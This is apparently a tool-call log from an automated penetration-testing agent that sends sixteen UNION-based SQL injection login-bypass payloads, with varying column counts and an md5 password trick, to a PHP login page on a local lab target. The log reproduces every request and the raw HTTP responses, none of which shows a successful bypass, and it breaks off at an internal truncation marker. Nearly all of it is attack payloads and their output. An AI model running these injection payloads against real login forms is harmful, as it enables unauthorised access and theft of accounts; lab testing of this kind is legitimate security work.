# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MpqMjIpvqugtj9ByTz0s79EZeL
- **Identifier**: sqli_union_16cols

## Parameters

### Parsed Parameters (YAML)

``````````yaml
body: username={{params(u)}}&password=zzz&submit=submit
concurrent: 8
content-type: application/x-www-form-urlencoded
delay-seconds: 0
form: {}
fuzztag: true
https: auto
keyword: Success
max-body-size: 256
max-requests: 16
method: POST
query: {}
redirect-times: 0
runtime_id: b0d5dfdd-d355-40ed-86d6-c733257b21ba
timeout: 10
url: http://127.0.0.1:32827/index.php
variables:
    u:
        - xxx' UNION SELECT 'zzz',md5('zzz'),1,1,1,1,1,1,1,1,1,1,1,1,1,1-- -
        - xxx' UNION SELECT 'zzz',md5('zzz'),1,1,1,1,1,1,1,1,1,1,1,1,1-- -
        - xxx' UNION SELECT 'zzz',md5('zzz'),1,1,1,1,1,1,1,1,1,1,1,1-- -
        - xxx' UNION SELECT 'zzz',md5('zzz'),1,1,1,1,1,1,1,1,1,1,1-- -
        - xxx' UNION SELECT 'zzz',md5('zzz'),1,1,1,1,1,1,1,1,1,1-- -
        - xxx' UNION SELECT 'zzz',md5('zzz'),1,1,1,1,1,1,1,1,1-- -
        - xxx' UNION SELECT 'zzz',md5('zzz'),1,1,1,1,1,1,1,1-- -
        - xxx' UNION SELECT 'zzz',md5('zzz'),1,1,1,1,1,1,1-- -
        - xxx' UNION SELECT 'zzz',md5('zzz'),1,1,1,1,1,1-- -
        - xxx' UNION SELECT 'zzz',md5('zzz'),1,1,1,1,1-- -
        - xxx' UNION SELECT 'zzz',md5('zzz'),1,1,1,1-- -
        - xxx' UNION SELECT 'zzz',md5('zzz'),1,1,1-- -
        - xxx' UNION SELECT 'zzz',md5('zzz'),1,1-- -
        - xxx' UNION SELECT 'zzz',md5('zzz'),1-- -
        - xxx' UNION SELECT 'zzz','zzz','zzz','zzz','zzz','zzz','zzz','zzz','zzz','zzz'-- -
        - xxx' UNION SELECT 'zzz','zzz','zzz','zzz','zzz','zzz','zzz','zzz','zzz'-- -
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 23,
      "duration_ms": 33,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "Success",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/index.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /index.php HTTP/1.1\r\nHost: 127.0.0.1:32827\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 102\r\n\r\nusername=xxx' UNION SELECT 'zzz',md5('zzz'),1,1,1,1,1,1,1,1,1,1,1,1,1,1-- -\u0026password=zzz\u0026submit=submit",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 352,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:56:53 GMT\r\nServer: Apache/2.4.41 (Ubuntu)\r\nSet-Cookie: PHPSESSID=a54bi6gi21mb6n0cek0hhshmjc; path=/\r\nExpires: Thu, 19 Nov 1981 08:52:00 GMT\r\nCache-Control: no-store, no-cache, must-revalidate\r\nPragma: no-cache\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 23\r\n\r\n{\"response\":\"username\"}",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2986550964.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:56:53 GMT\r\nServer: Apache/2.4.41 (Ubuntu)\r\nSet-Cookie: PHPSESSID=a54bi6gi21mb6n0cek0hhshmjc; path=/\r\nExpires: Thu, 19 Nov 1981 08:52:00 GMT\r\nCache-Control: no-store, no-cache, must-revalidate\r\nPragma: no-cache\r\nCo",
      "response_received": true,
      "response_size": 339,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32827/index.php"
    },
    {
      "artifact_error": null,
      "body_size": 23,
      "duration_ms": 25,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "Success",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/index.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /index.php HTTP/1.1\r\nHost: 127.0.0.1:32827\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 100\r\n\r\nusername=xxx' UNION SELECT 'zzz',md5('zzz'),1,1,1,1,1,1,1,1,1,1,1,1,1-- -\u0026password=zzz\u0026submit=submit",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 350,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:56:53 GMT\r\nServer: Apache/2.4.41 (Ubuntu)\r\nSet-Cookie: PHPSESSID=neg7fi3fj6ull0csl8gq4ikki2; path=/\r\nExpires: Thu, 19 Nov 1981 08:52:00 GMT\r\nCache-Control: no-store, no-cache, must-revalidate\r\nPragma: no-cache\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 23\r\n\r\n{\"response\":\"username\"}",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-616443994.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:56:53 GMT\r\nServer: Apache/2.4.41 (Ubuntu)\r\nSet-Cookie: PHPSESSID=neg7fi3fj6ull0csl8gq4ikki2; path=/\r\nExpires: Thu, 19 Nov 1981 08:52:00 GMT\r\nCache-Control: no-store, no-cache, must-revalidate\r\nPragma: no-cache\r\nCo",
      "response_received": true,
      "response_size": 339,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32827/index.php"
    },
    {
      "artifact_error": null,
      "body_size": 23,
      "duration_ms": 37,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "Success",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/index.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /index.php HTTP/1.1\r\nHost: 127.0.0.1:32827\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 98\r\n\r\nusername=xxx' UNION SELECT 'zzz',md5('zzz'),1,1,1,1,1,1,1,1,1,1,1,1-- -\u0026password=zzz\u0026submit=submit",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 347,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:56:53 GMT\r\nServer: Apache/2.4.41 (Ubuntu)\r\nSet-Cookie: PHPSESSID=q925m612ris4dogoo56t6caebi; path=/\r\nExpires: Thu, 19 Nov 1981 08:52:00 GMT\r\nCache-Control: no-store, no-cache, must-revalidate\r\nPragma: no-cache\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 23\r\n\r\n{\"response\":\"username\"}",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1136007129.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:56:53 GMT\r\nServer: Apache/2.4.41 (Ubuntu)\r\nSet-Cookie: PHPSESSID=q925m612ris4dogoo56t6caebi; path=/\r\nExpires: Thu, 19 Nov 1981 08:52:00 GMT\r\nCache-Control: no-store, no-cache, must-revalidate\r\nPragma: no-cache\r\nCo",
      "response_received": true,
      "response_size": 339,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32827/index.php"
    },
    {
      "artifact_error": null,
      "body_size": 23,
      "duration_ms": 30,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "Success",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/index.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /index.php HTTP/1.1\r\nHost: 127.0.0.1:32827\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 96\r\n\r\nusername=xxx' UNION SELECT 'zzz',md5('zzz'),1,1,1,1,1,1,1,1,1,1,1-- -\u0026password=zzz\u0026submit=submit",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 345,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:56:53 GMT\r\nServer: Apache/2.4.41 (Ubuntu)\r\nSet-Cookie: PHPSESSID=4ofl4gfarpot167fmfpl9f66ch; path=/\r\nExpires: Thu, 19 Nov 1981 08:52:00 GMT\r\nCache-Control: no-store, no-cache, must-revalidate\r\nPragma: no-cache\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 23\r\n\r\n{\"response\":\"username\"}",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1418752919.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:56:53 GMT\r\nServer: Apache/2.4.41 (Ubuntu)\r\nSet-Cookie: PHPSESSID=4ofl4gfarpot167fmfpl9f66ch; path=/\r\nExpires: Thu, 19 Nov 1981 08:52:00 GMT\r\nCache-Control: no-store, no-cache, must-revalidate\r\nPragma: no-cache\r\nCo",
      "response_received": true,
      "response_size": 339,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32827/index.php"
    },
    {
      "artifact_error": null,
      "body_size": 23,
      "duration_ms": 9,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 5,
      "keyword": "Success",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/index.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /index.php HTTP/1.1\r\nHost: 127.0.0.1:32827\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 94\r\n\r\nusername=xxx' UNION SELECT 'zzz',md5('zzz'),1,1,1,1,1,1,1,1,1,1-- -\u0026password=zzz\u0026submit=submit",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 343,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:56:53 GMT\r\nServer: Apache/2.4.41 (Ubuntu)\r\nSet-Cookie: PHPSESSID=n4u09dbi4osl9sia0norun8kg7; path=/\r\nExpires: Thu, 19 Nov 1981 08:52:00 GMT\r\nCache-Control: no-store, no-cache, must-revalidate\r\nPragma: no-cache\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 23\r\n\r\n{\"response\":\"username\"}",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1525060175.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:56:53 GMT\r\nServer: Apache/2.4.41 (Ubuntu)\r\nSet-Cookie: PHPSESSID=n4u09dbi4osl9sia0norun8kg7; path=/\r\nExpires: Thu, 19 Nov 1981 08:52:00 GMT\r\nCache-Control: no-store, no-cache, must-revalidate\r\nPragma: no-cache\r\nCo",
      "response_received": true,
      "response_size": 339,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32827/index.php"
    },
    {
      "artifact_error": null,
      "body_size": 23,
      "duration_ms": 36,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 6,
      "keyword": "Success",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/index.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /index.php HTTP/1.1\r\nHost: 127.0.0.1:32827\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 92\r\n\r\nusername=xxx' UNION SELECT 'zzz',md5('zzz'),1,1,1,1,1,1,1,1,1-- -\u0026password=zzz\u0026submit=submit",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 341,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:56:53 GMT\r\nServer: Apache/2.4.41 (Ubuntu)\r\nSet-Cookie: PHPSESSID=j6etto7q341nf0e5utgo2m9898; path=/\r\nExpires: Thu, 19 Nov 1981 08:52:00 GMT\r\nCache-Control: no-store, no-cache, must-revalidate\r\nPragma: no-cache\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 23\r\n\r\n{\"response\":\"username\"}",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-59521455.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:56:53 GMT\r\nServer: Apache/2.4.41 (Ubuntu)\r\nSet-Cookie: PHPSESSID=j6etto7q341nf0e5utgo2m9898; path=/\r\nExpires: Thu, 19 Nov 1981 08:52:00 GMT\r\nCache-Control: no-store, no-cache, must-revalidate\r\nPragma: no-cache\r\nCo",
      "response_received": true,
      "response_size": 339,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32827/index.php"
    },
    {
      "artifact_error": null,
      "body_size": 23,
      "duration_ms": 28,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 7,
      "keyword": "Success",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/index.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /index.php HTTP/1.1\r\nHost: 127.0.0.1:32827\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 90\r\n\r\nusername=xxx' UNION SELECT 'zzz',md5('zzz'),1,1,1,1,1,1,1,1-- -\u0026password=zzz\u0026submit=submit",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 339,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:56:53 GMT\r\nServer: Apache/2.4.41 (Ubuntu)\r\nSet-Cookie: PHPSESSID=8ftk2024t4231r13jvguh8s7n7; path=/\r\nExpires: Thu, 19 Nov 1981 08:52:00 GMT\r\nCache-Control: no-store, no-cache, must-revalidate\r\nPragma: no-cache\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 23\r\n\r\n{\"response\":\"username\"}",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2607462967.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:56:53 GMT\r\nServer: Apache/2.4.41 (Ubuntu)\r\nSet-Cookie: PHPSESSID=8ftk2024t4231r13jvguh8s7n7; path=/\r\nExpires: Thu, 19 Nov 1981 08:52:00 GMT\r\nCache-Control: no-store, no-cache, must-revalidate\r\nPragma: no-cache\r\nCo",
      "response_received": true,
      "response_size": 339,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32827/index.php"
    },
    {
      "artifact_error": null,
      "body_size": 23,
      "duration_ms": 18,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 8,
      "keyword": "Success",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/index.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /index.php HTTP/1.1\r\nHost: 127.0.0.1:32827\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 88\r\n\r\nusername=xxx' UNION SELECT 'zzz',md5('zzz'),1,1,1,1,1,1,1-- -\u0026password=zzz\u0026submit=submit",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 337,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:56:53 GMT\r\nServer: Apache/2.4.41 (Ubuntu)\r\nSet-Cookie: PHPSESSID=hjlnfb3lv0jiv9lgkci6mc92rq; path=/\r\nExpires: Thu, 19 Nov 1981 08:52:00 GMT\r\nCache-Control: no-store, no-cache, must-revalidate\r\nPragma: no-cache\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 23\r\n\r\n{\"response\":\"username\"}",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1769254487.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:56:53 GMT\r\nServer: Apache/2.4.41 (Ubuntu)\r\nSet-Cookie: PHPSESSID=hjlnfb3lv0jiv9lgkci6mc92rq; path=/\r\nExpires: Thu, 19 Nov 1981 08:52:00 GMT\r\nCache-Control: no-store, no-cache, must-revalidate\r\nPragma: no-cache\r\nCo",
      "response_received": true,
      "response_size": 339,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32827/index.php"
    },
    {
      "artifact_error": null,
      "body_size": 23,
      "duration_ms": 25,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 9,
      "keyword": "Success",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/index.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /index.php HTTP/1.1\r\nHost: 127.0.0.1:32827\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 86\r\n\r\nusername=xxx' UNION SELECT 'zzz',md5('zzz'),1,1,1,1,1,1-- -\u0026password=zzz\u0026submit=submit",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 335,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:56:53 GMT\r\nServer: Apache/2.4.41 (Ubuntu)\r\nSet-Cookie: PHPSESSID=l79earnfoer5so5tsnjede5ahv; path=/\r\nExpires: Thu, 19 Nov 1981 08:52:00 GMT\r\nCache-Control: no-store, no-cache, must-revalidate\r\nPragma: no-cache\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 23\r\n\r\n{\"response\":\"username\"}",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1031561096.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:56:53 GMT\r\nServer: Apache/2.4.41 (Ubuntu)\r\nSet-Cookie: PHPSESSID=l79earnfoer5so5tsnjede5ahv; path=/\r\nExpires: Thu, 19 Nov 1981 08:52:00 GMT\r\nCache-Control: no-store, no-cache, must-revalidate\r\nPragma: no-cache\r\nCo",
      "response_received": true,
      "response_size": 339,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32827/index.php"
    },
    {
      "artifact_error": null,
      "body_size": 23,
      "duration_ms": 27,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 10,
      "keyword": "Success",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/index.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /index.php HTTP/1.1\r\nHost: 127.0.0.1:32827\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 84\r\n\r\nusername=xxx' UNION SELECT 'zzz',md5('zzz'),1,1,1,1,1-- -\u0026password=zzz\u0026submit=submit",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 333,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:56:53 GMT\r\nServer: Apache/2.4.41 (Ubuntu)\r\nSet-Cookie: PHPSESSID=bi4au78m527hto28tmm9q9djlh; path=/\r\nExpires: Thu, 19 Nov 1981 08:52:00 GMT\r\nCache-Control: no-store, no-cache, must-revalidate\r\nPragma: no-cache\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 23\r\n\r\n{\"response\":\"username\"}",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2381164282.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:56:53 GMT\r\nServer: Apache/2.4.41 (Ubuntu)\r\nSet-Cookie: PHPSESSID=bi4au78m527hto28tmm9q9djlh; path=/\r\nExpires: Thu, 19 Nov 1981 08:52:00 GMT\r\nCache-Control: no-store, no-cache, must-revalidate\r\nPragma: no-cache\r\nCo",
      "response_received": true,
      "response_size": 339,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32827/index.php"
    },
    {
      "artifact_error": null,
      "body_size": 23,
      "duration_ms": 27,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 11,
      "keyword": "Success",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/index.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /index.php HTTP/1.1\r\nHost: 127.0.0.1:32827\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/8

... [truncated 4330 tokens, 50368 bytes and 1036 lines from the middle; inspect artifacts (see ARTIFACT: paths)] ...

.0.0.1:32827/index.php -> status=200, body=23 bytes, duration=9ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [8/16] http://127.0.0.1:32827/index.php -> status=200, body=23 bytes, duration=18ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [2/16] http://127.0.0.1:32827/index.php -> status=200, body=23 bytes, duration=25ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [7/16] http://127.0.0.1:32827/index.php -> status=200, body=23 bytes, duration=28ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [4/16] http://127.0.0.1:32827/index.php -> status=200, body=23 bytes, duration=30ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [1/16] http://127.0.0.1:32827/index.php -> status=200, body=23 bytes, duration=33ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [6/16] http://127.0.0.1:32827/index.php -> status=200, body=23 bytes, duration=36ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [3/16] http://127.0.0.1:32827/index.php -> status=200, body=23 bytes, duration=37ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [9/16] http://127.0.0.1:32827/index.php -> status=200, body=23 bytes, duration=25ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [10/16] http://127.0.0.1:32827/index.php -> status=200, body=23 bytes, duration=27ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [11/16] http://127.0.0.1:32827/index.php -> status=200, body=23 bytes, duration=27ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [12/16] http://127.0.0.1:32827/index.php -> status=200, body=23 bytes, duration=25ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [13/16] http://127.0.0.1:32827/index.php -> status=200, body=23 bytes, duration=28ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [14/16] http://127.0.0.1:32827/index.php -> status=200, body=23 bytes, duration=29ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [15/16] http://127.0.0.1:32827/index.php -> status=200, body=23 bytes, duration=23ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [16/16] http://127.0.0.1:32827/index.php -> status=200, body=23 bytes, duration=20ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-3074839879.txt
[info] === Batch Request Summary ===
Total: 16, Sent: 16, Responses: 16, Filtered: 0, Transport errors: 0
Status distribution: map[200:16]

--- Request #1 ---
URL: http://127.0.0.1:32827/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 23 bytes
Duration: 33ms
request #1 packet (preview):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32827
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 102

username=xxx' UNION SELECT 'zzz',md5('zzz'),1,1,1,1,1,1,1,1,1,1,1,1,1,1-- -&password=zzz&submit=submit
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2986550964.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 16:56:53 GMT
Server: Apache/2.4.41 (Ubuntu)
Set-Cookie: PHPSESSID=a54bi6gi21mb6n0cek0hhshmjc; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Co
Keyword Match: not found

--- Request #2 ---
URL: http://127.0.0.1:32827/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 23 bytes
Duration: 25ms
request #2 packet (preview):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32827
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 100

username=xxx' UNION SELECT 'zzz',md5('zzz'),1,1,1,1,1,1,1,1,1,1,1,1,1-- -&password=zzz&submit=submit
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-616443994.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 16:56:53 GMT
Server: Apache/2.4.41 (Ubuntu)
Set-Cookie: PHPSESSID=neg7fi3fj6ull0csl8gq4ikki2; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Co
Keyword Match: not found

--- Request #3 ---
URL: http://127.0.0.1:32827/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 23 bytes
Duration: 37ms
request #3 packet (preview):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32827
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 98

username=xxx' UNION SELECT 'zzz',md5('zzz'),1,1,1,1,1,1,1,1,1,1,1,1-- -&password=zzz&submit=submit
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1136007129.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 16:56:53 GMT
Server: Apache/2.4.41 (Ubuntu)
Set-Cookie: PHPSESSID=q925m612ris4dogoo56t6caebi; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Co
Keyword Match: not found

--- Request #4 ---
URL: http://127.0.0.1:32827/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 23 bytes
Duration: 30ms
request #4 packet (preview):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32827
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 96

username=xxx' UNION SELECT 'zzz',md5('zzz'),1,1,1,1,1,1,1,1,1,1,1-- -&password=zzz&submit=submit
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1418752919.txt
Response (truncated):
